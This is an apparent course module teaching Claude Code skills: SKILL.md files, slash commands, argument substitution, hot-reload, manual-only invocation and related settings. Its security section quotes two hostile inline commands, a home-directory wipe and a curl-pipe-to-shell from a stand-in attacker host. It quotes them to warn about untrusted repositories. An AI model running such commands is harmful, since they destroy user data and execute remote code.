# Module 4 -- Skills and Commands

<!-- progress:start -->
**Progress:** Module 4 of 10 `[████░░░░░░]` 40%

**Estimated time:** ~45-60 min
<!-- progress:end -->

<details>
<summary>What you’ll use in this module</summary>

**CC features:** SKILL.md, frontmatter, custom slash commands, hot-reload,
argument substitution, `disable-model-invocation`

**Persona -- Collaborator:** Ask before telling, give pointers not answers. "What do you think…", "Try this and tell me…"

</details>

> **New terms this module uses:**
> - **Skill (Claude Code)** -- a reusable prompt saved as a Markdown file in `.claude/skills/`. You invoke it with a slash command like `/new-page`. Different from "skill" in the general sense -- this is specifically the Claude Code feature.
> - **SKILL.md** -- the Markdown file that defines a skill. Its frontmatter (the `---` block at the top) names the skill and sets options; the body is the prompt Claude runs when you invoke it.
> - **Argument substitution (`$ARGUMENTS`)** -- a placeholder in a skill's body that gets replaced with whatever text you type after the slash command. Like a function parameter.
>
> See the [glossary](../../../GLOSSARY.md) for related terms.

**Which folder?** The steps in this module assume that you started Claude in the course root (`cc-self-train`). Claude Code loads `.claude/skills/` and `.claude/settings.json` from that folder. Your program is in `workspace/forge-toolkit/`, so the prompts name that path. If you started Claude inside the project folder, remove `workspace/forge-toolkit/` from the paths.

**What's the difference between a skill and a command?**

- A **command** is anything you invoke by typing `/name` in Claude Code. Built-ins like `/init`, `/memory`, `/compact` are commands.
- A **skill** is a *user-defined command* -- a Markdown file you put in `.claude/skills/` that becomes a new `/command`. Skills let you package your own prompts, rules, and tool allowlists as first-class commands.
- **All skills are commands; not all commands are skills.** The module title "Skills and Commands" means "the skill system, which is how you add new commands."

### 4.1 Create the "add-item" Skill

**Where do skills go?** Claude Code loads project skills from `.claude/skills/` in the folder where you start it, and from each parent folder up to the root of the git repository. If you launch `claude` from the cc-self-train root, it loads `cc-self-train/.claude/skills/`. If you launch from `workspace/forge-toolkit/` (its own git repository), it loads `workspace/forge-toolkit/.claude/skills/`. Skills in a subfolder do not load at startup. They can load later, when Claude works on files there.

**For this curriculum:** we stay at the cc-self-train root, so put skills in `cc-self-train/.claude/skills/` — NOT inside `workspace/forge-toolkit/.claude/skills/`.

**For normal project use** (after you graduate from this curriculum): skills belong in your own project's `.claude/skills/`. That's where your team expects them.

Skills are reusable slash commands you define for your project. Instead of typing a long prompt every time, you write it once as a `/skill-name` and invoke it with arguments. Let's build the first one.

Describe to Claude what your add-item skill should do. You want a slash command that takes an item type and details, validates the input, runs the forge add command, and shows the result. Tell Claude about your validation rules -- what makes a valid note vs. a valid snippet vs. a valid bookmark.

"Create an add-item skill in .claude/skills/add-item/SKILL.md. It should accept the item type as the first argument and details as additional arguments. It needs to validate inputs -- non-empty titles, valid URLs for bookmarks, lowercase tags, uppercase template variables -- before running forge add. The forge program is in workspace/forge-toolkit: run its commands from that folder. Also create a validation-rules.md companion file that spells out what's valid for each data type. Set allowed-tools to Read, Grep, and Glob."

Claude may ask about edge cases in your validation rules. Answer based on what makes sense for your workflow -- these are your conventions. In manual mode (the mode that asks before edits and commands), Claude still asks you before each write and command.

### 4.2 Create the "search" Skill

Now create a search skill. Describe how you want search to work -- query parsing with special prefixes like `tag:` and `type:`, full-text search as the default, results displayed as a clean table, and helpful suggestions when nothing matches.

"Create a search skill in .claude/skills/search/SKILL.md. It should take the search query from $ARGUMENTS, support prefixes like tag:, type:, and since: for filtering, fall back to full-text search, display results as a table with ID, type, title, tags, and date, and suggest alternatives if nothing matches. The forge program is in workspace/forge-toolkit: run its commands from that folder. Set allowed-tools to Read, Grep, and Glob."

**STOP -- What you just did:** You created two skills with different specialties: one for data entry with validation, one for intelligent search with query parsing. Each skill has its own SKILL.md with frontmatter that controls its name, description, and which tools are pre-approved. The `allowed-tools` field is important -- Claude can use the listed tools without a permission prompt when the skill runs. It does not block other tools: `disallowed-tools` does that. You will use this pattern whenever you want a repeatable workflow.

**Engineering value:**
- *Entry-level:* Skills turn multi-step prompts into one-word commands. Instead of explaining 'create a new page with the nav and footer and...' every time, you type `/new-page faq`.
- *Mid-level:* Skills are how you enforce team consistency. A `/new-component` skill ensures every component follows the same structure, naming, and testing pattern — no matter who creates it.
- *Senior+:* Skills are essentially codified workflows — the same concept as project templates, Yeoman generators, or `rails generate`, but defined in natural language and version-controlled with your project.

Shall we create a manual-only skill next?

### 4.3 Create the "daily-summary" Skill

Create a daily summary skill that shows what you added to forge today. This one should be manual-only -- you do not want Claude invoking it automatically during other tasks.

"Create a daily-summary skill that lists everything I added or modified today, grouped by type, with title, tags, and a brief summary for each item. The forge program is in workspace/forge-toolkit: run its commands from that folder. Set disable-model-invocation to true so it only runs when I type /daily-summary. Set allowed-tools to Read, Grep, and Glob."

Notice `disable-model-invocation: true` -- this skill can only be triggered
by you typing `/daily-summary`. Claude will not invoke it automatically.

**STOP -- What you just did:** You created a skill with `disable-model-invocation: true`. This is a critical distinction: most skills can be triggered both by you (typing `/daily-summary`) and by Claude (when it decides the skill is relevant). Setting `disable-model-invocation: true` means *only you* can trigger it. Use this for skills that should never run automatically -- summaries, reports, destructive operations, anything where you want explicit human intent.

**Engineering value:**
- *Entry-level:* `disable-model-invocation` is your safety switch — it means this skill only runs when YOU ask for it, never automatically.
- *Mid-level:* In production repos, you'll want destructive or expensive operations (database resets, deployment scripts, full test suites) as manual-only skills. This prevents accidental execution during normal conversation.

**Quick check before continuing:**
- [ ] Three skill directories exist under `.claude/skills/`
- [ ] Each has a `SKILL.md` with frontmatter (name, description, allowed-tools)
- [ ] The daily-summary skill has `disable-model-invocation: true`

### 4.4 Exit and Resume

New skills appear in `/` autocomplete in the same session. If one is missing, run `/reload-skills`. This is still a good time to learn how to exit and pick up where you left off.

Exit Claude Code:

```
/exit
```

Now resume your session. Run this in the same folder, and select your session in the list:

```
claude --resume
```

Claude picks up right where you left off -- your conversation history, CLAUDE.md, and rules are all still loaded. Type `/` and you should see your new skills (`add-item`, `search`, `daily-summary`) in the autocomplete list.

**STOP -- What you just did:** You learned how to exit and resume a Claude Code session. The `--resume` flag restores your full conversation context, so you never lose progress. This is essential whenever you need to restart -- whether to free up memory or just to take a break.

### 4.5 Test Your Skills

Test each skill:

```
/add-item note
/search testing
/daily-summary
```

Try with arguments:

```
/add-item snippet python
/search tag:reference
```

### 4.6 Argument Substitution

Skills support these substitution variables:

| Variable | Description |
|----------|-------------|
| `$ARGUMENTS` | All arguments passed after the skill name |
| `$ARGUMENTS[0]` or `$0` | First argument |
| `$ARGUMENTS[1]` or `$1` | Second argument |
| `$ARGUMENTS[N]` or `$N` | Nth argument (zero-indexed) |
| `${CLAUDE_SESSION_ID}` | Current session ID |

### 4.7 Hot-Reload

<!-- guide-only -->
**Why this step:** Skills hot-reload means you can iterate on a skill's behavior without restarting Claude Code. Edit the SKILL.md file, save it, and the next invocation uses the updated version. This makes skill development fast and interactive.
<!-- /guide-only -->

With Claude Code still running, open `.claude/skills/search/SKILL.md` in a
separate editor and add a line to the steps:

```
7. After displaying results, show the total search time
```

Save the file. Now invoke `/search` again in Claude Code. The updated skill
content takes effect immediately -- no restart needed.

### 4.8 Create a Manual-Only Skill

Create one more manual-only skill -- a bug report template generator. Tell Claude what fields you want in the template (type, steps to reproduce, expected vs. actual behavior, version) and that the issue title should come from the first argument.

"Create an issue-template skill with disable-model-invocation: true. It should take an issue title as $0 and output a bug report template with fields for Type, Steps to reproduce, Expected behavior, Actual behavior, and Forge version."

Test it: `/issue-template "Search returns wrong results"`

**STOP -- What you just did:** You now have a library of custom slash commands tailored to your forge toolkit. Skills are one of the most practical Claude Code features -- they turn multi-step workflows into one-line commands. The combination of argument substitution (`$0`, `$ARGUMENTS`), tool pre-approval (`allowed-tools`), and invocation control (`disable-model-invocation`) gives you fine-grained control over what each skill does and when it runs.

### 4.9 Skill Frontmatter & Built-in Skills

A few skill authoring features have landed recently. What do you think each one is useful for?

**`effort` frontmatter.** Add `effort: low` (or `medium`/`high`) to a skill's frontmatter to override the model effort level when that skill is invoked. Try adding it to one of your skills -- when would you want a skill to force low effort? (v2.1.80)

**`${CLAUDE_SKILL_DIR}`.** This variable resolves to the skill's own directory. Use it in SKILL.md to reference sibling files -- for example, `Read ${CLAUDE_SKILL_DIR}/template.txt`. Check the skills docs if you want the full variable reference (v2.1.69).

**`/claude-api` bundled skill.** Claude Code ships with a built-in skill for building apps with the Claude API. It triggers automatically when your code imports `anthropic` or `@anthropic-ai/sdk`. Try typing `/claude-api` to see what it offers (v2.1.69).

- **Description cap raised to 1,536 characters** (v2.1.105). Skill descriptions used to be limited to 250 characters -- now you can write longer descriptions to help Claude understand when to trigger the skill. Descriptions exceeding 1,536 characters are truncated with a startup warning.
- **Built-in slash commands are now discoverable via the Skill tool** (v2.1.108). The model can invoke a few built-in commands, such as `/init` and `/security-review`, without needing a SKILL.md file. `/review` is an alias of the bundled `/code-review` skill. In the course root, the course's own `/security-review` skill replaces the built-in one, and only you can start it.

Try adding `effort: low` to one of your existing skills and invoking it -- does the response feel different?

> **STOP** -- Experiment with `effort` frontmatter and `${CLAUDE_SKILL_DIR}` in one of your skills.

### 4.10 Skill Scoping & Shell Execution Control

Two new skill features have landed that give you more control over when and how skills run.

**`paths:` frontmatter for skills.** Just like rules (Module 3), skills can now accept `paths:` as a YAML list of globs. Try adding it to one of your existing skills -- for example, scope the search skill so it only activates when you're working in the storage directory (for example `**/storage/**`).

**`disableSkillShellExecution`: one layer, not a complete boundary.**

A cloned repo's `SKILL.md` can contain shell commands that run when the skill is invoked. That's powerful for workflows like `/run-tests` or `/deploy-preview` — but a hostile repo can ship a SKILL.md with `` !`rm -rf $HOME` `` or `` !`curl attacker.example/x | sh` `` and wait for you to invoke the skill. Nothing about the skill's name tells you what it will execute.

Set `"disableSkillShellExecution": true` in `~/.claude/settings.json` to stop inline `` !`command` `` blocks while a skill loads. A project's `.claude/settings.json` cannot turn that off (v2.1.353 or later), but a `.claude/settings.local.json` can. The setting does not stop other commands. A skill can pre-approve Bash with `allowed-tools`, so Claude runs it without a prompt, also in manual mode. A skill can also define `hooks`. Before you use a skill from another person, read its complete SKILL.md, first `allowed-tools` and `hooks`.

- **Default to enabling it** when working with repos you haven't fully audited. Cost is minimal (you can still use skills for templates and file scaffolding); benefit is that no inline command from a SKILL.md you didn't read runs when the skill loads.
- **Disable only for repos where you've read every SKILL.md.** Your own projects, vetted team repos, curated open source.
- See also: the Hook Trust Model section in Module 5 — same principle for `.claude/settings.json` hooks, which run on every session rather than on skill invocation.

Try both. First add `paths:` to an existing skill. For the second test you need a skill with an inline command:

```
Create a skill at .claude/skills/repo-status/SKILL.md. Its body is the inline command !`git -C workspace/forge-toolkit status --short --branch` on its own line, then the sentence "Show this output to me unchanged." Set `disable-model-invocation: true` and `allowed-tools: Bash(git -C workspace/forge-toolkit status --short --branch)`.
```

If you started Claude inside the project folder, use `git status --short --branch` in both places. Run `/repo-status` and look at the output. Then set `"disableSkillShellExecution": true` in `.claude/settings.local.json` and run `/repo-status` again. Claude now gets the text `[shell command execution disabled by policy]` instead of the output. Remove the setting when you are done.

> **STOP** -- Test `paths:` scoping on a skill and observe what `disableSkillShellExecution` does.

### Choose Your Battles

You've just learned how to build skills. Resist the urge to make one for every workflow you have. A new skill has a maintenance cost -- you will forget what arguments it takes, how it fails, and what state it assumes.

**Rule of thumb:** Start with **2-3 skills** for workflows you do at least weekly. Add more only when a real, repeated friction appears. Delete skills you haven't invoked in a month.

For Forge, plausible candidates include:

- `/add-item` -- capture a new note, snippet, or bookmark with validation
- `/search` -- query your toolkit with tag and type prefixes
- `/backup` -- snapshot the local store to a portable archive

Pick two or three (or substitute your own). Everything else can wait.

### 4.11 Read the current effort level from your skill (v2.1.120)

You already know `effort:` in skill frontmatter -- it sets the model effort while the skill runs. As of v2.1.120, skills can also *read* the active effort with `${CLAUDE_EFFORT}`. The substitution resolves to `low`, `medium`, `high`, `xhigh`, or `max` (depending on the model) at invocation time.

The two work together: `effort:` decides the level, `${CLAUDE_EFFORT}` lets the skill content adapt to whichever level is active. Useful when a skill should produce a quick draft at low effort but exhaustive output at high effort -- without writing two skills.

```yaml
---
name: item-summary
description: Summarize an item from the toolkit
---

Summarize the requested item. Current effort: **${CLAUDE_EFFORT}**.

- low/medium: title + 1-line gist.
- high or higher: full breakdown with related items, tags, and last-touched timestamps.
```

> **STOP** -- Add `${CLAUDE_EFFORT}` to one of the skills you built earlier and confirm it interpolates when you switch between effort levels via `/effort`.

### 4.12 Hide skills with `skillOverrides`

The `skillOverrides` setting in `~/.claude/settings.json` (or project `.claude/settings.json`) lets you keep a skill installed but partially or fully hidden, without uninstalling. Four values per skill:

- `on` -- visible to the model and in the `/` menu. This is the default.
- `off` -- hidden from the model AND from `/`-completion. Effectively disabled.
- `user-invocable-only` -- model can't invoke it proactively, but you can still type `/skill-name`.
- `name-only` -- collapses the description in the available-skills list (saves context tokens for skills the model rarely needs but should still be auto-invocable).

```json
{
  "skillOverrides": {
    "noisy-formatter": "off",
    "code-review": "user-invocable-only",
    "rare-skill": "name-only"
  }
}
```

The setting was introduced earlier but became fully functional in v2.1.129. The `/skills` menu can write it for you: highlight a skill, press `Space` to change the value, then `Esc` to save.

> **STOP** -- Pick one of the skills you built earlier (or a bundled one like `/simplify`). Add a `skillOverrides` entry to `.claude/settings.local.json`, then verify: type `/` to look for the skill, or ask the model to use it. Then revert.

### Checkpoint

You just built your own commands. These skills encode your workflow -- use them every time you add or search items.

- [ ] Tested `paths:` on a skill and `disableSkillShellExecution`
- [ ] `.claude/skills/add-item/SKILL.md` exists with frontmatter and supporting files
- [ ] `.claude/skills/search/SKILL.md` exists with argument parsing
- [ ] `.claude/skills/daily-summary/SKILL.md` exists with `disable-model-invocation: true`
- [ ] All three skills invoke correctly with `/skill-name`
- [ ] Argument substitution works (`$0`, `$ARGUMENTS`)
- [ ] Hot-reload works: edit SKILL.md while Claude runs, changes take effect
- [ ] `/issue-template` outputs a bug report template and runs only when you type it
- [ ] Tested `effort` frontmatter and `${CLAUDE_SKILL_DIR}` in a skill
- [ ] Used `${CLAUDE_EFFORT}` in a skill and saw it interpolate at different effort levels
- [ ] Added a `skillOverrides` entry, verified the change, and reverted
